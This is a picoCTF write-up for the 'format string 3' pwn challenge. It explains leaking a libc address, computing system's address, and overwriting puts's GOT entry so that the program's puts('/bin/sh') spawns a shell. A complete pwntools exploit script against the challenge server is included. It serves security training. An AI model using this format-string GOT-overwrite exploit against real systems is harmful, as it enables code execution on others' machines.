---
title: "format string 3"
date: 2026-12-20
platform: "picoCTF"
category: "pwn"
difficulty: "Hard"
points: 70
arch: "x86-64"
format: "ELF"
time: "1.5 hr"
minutes: 90
tags: ["format string", "GOT overwrite", "libc leak"]
class: ["Format string", "Leaks & ASLR"]
---
`file format-string-3`
![screenshot](/img/crackmes/format-string-3/c54ca5ea7c9da0d9498c440575f6a989.png)

`checksec format-string-3`
![screenshot](/img/crackmes/format-string-3/8a3f2b49c7c9652017fcfeb9742415e1.png)

and here is what we get from launching it:
![screenshot](/img/crackmes/format-string-3/88eb71d17b419bab6197d76925d03642.png)

the only thing I typed in is per usual just `test`

and here is the output after exploiting the format string vulnerability:
![screenshot](/img/crackmes/format-string-3/6b3736c2004175d8d5fa96ada0f6a2a0.png)

I found that our input goes on the stack at position 38:
![screenshot](/img/crackmes/format-string-3/724a216229c36e290fe23663e40428de.png)

we are also given a `setvbuf` address in libc:
![screenshot](/img/crackmes/format-string-3/beb683ee55279cbdd422713dcbbea7be.png)

`setvbuf` is a C standard library function that sets the buffering mode and buffer size for a `FILE` stream

ok so basically this is a pwntools `fmtstr` problem, and at the end of the program when we execute it, it does `puts` and `/bin/sh`

now, what if we switch that `puts` with `system`, `system` is the way to execute programs, and we already have `/bin/sh` so we do not have to write anything to `.bss` or anything alike

after running the program, I found the address of `puts`:

![screenshot](/img/crackmes/format-string-3/aab0ae41655110323f0e07264a456c5e.png)

now, gadgets: `system`, `bin/sh` and all of those live in the libc, so let's try to find them in the binary:

`readelf -s ./libc.so.6 | grep " system@"`

![screenshot](/img/crackmes/format-string-3/c6289ec8b28c98c5cb9db23deaa97a41.png)

so system offset is = `0x4f760`

so the math at runtime is: `system_addr = libc_base + 0x4f760`

So now, to find the base:

`setvbuf` lives in libc, so it's runtime address = libc_base + setvbuf_offset`

so if we just find the offset with the command:

`readelf -s ./libc.so.6 | grep " setvbuf@"`

![screenshot](/img/crackmes/format-string-3/b72c629629f7e5d18c5dee792daef358.png)

we can see that it is `0x7a3f0`

so now the pwntools script looks something like this

```python
from pwn import * 
context.binary = elf = ELF('/home/sin/Downloads/formatString/vuln')
#p = process(elf.path, cwd='/home/sin/Downloads/formatString')
p = remote('xebec.cylabacademy.net', 48912)


p.recvuntil(b'setvbuf in libc: ')
leak = p.recvline()
leak = int(leak.strip(), 16)
#the leak is ready, stripped of whitespace, and is base16

#readelf -s ./binary | grep " setvbuf@"
setvoffset = 0x7a3f0
#leaked address - applied offset of setvbuff
setvBase = leak - setvoffset

#readelf -s ./binary | grep " system@"
systemOffset = 0x4f760
#base address + offset of system in the file to actually get to the system
system = setvBase + systemOffset


payload = fmtstr_payload(38, {elf.got['puts']: system})
p.send(payload)
p.interactive()
#fmtstr slot 38
```

some might find the `elf.got['puts']` line confusing, so .got is GOT (Global Offset Table), it is a table of function pointer slots in the binary's writable memory, one slot per external (libc) function it calls, so what `elf.got['puts']` gave us was the address of that slot (where the pointer lives in the binary), not the pointers value

and the reason for it being the attack target is because it is writable, and the program jumps through it -> overwrite `puts`'s slot with `system`'s address, and the next `puts(x)` runs `system(x)`. That is exaclty what the offset 38 did

its pretty simple and self explanatory, the fact that the program `puts` /bin/sh makes it way easier for us, and we just have to replace the 'puts' with `system`

here it is in action:

![screenshot](/img/crackmes/format-string-3/5e7dd5109470ed7fc793c3aff5e6ef9b.png)
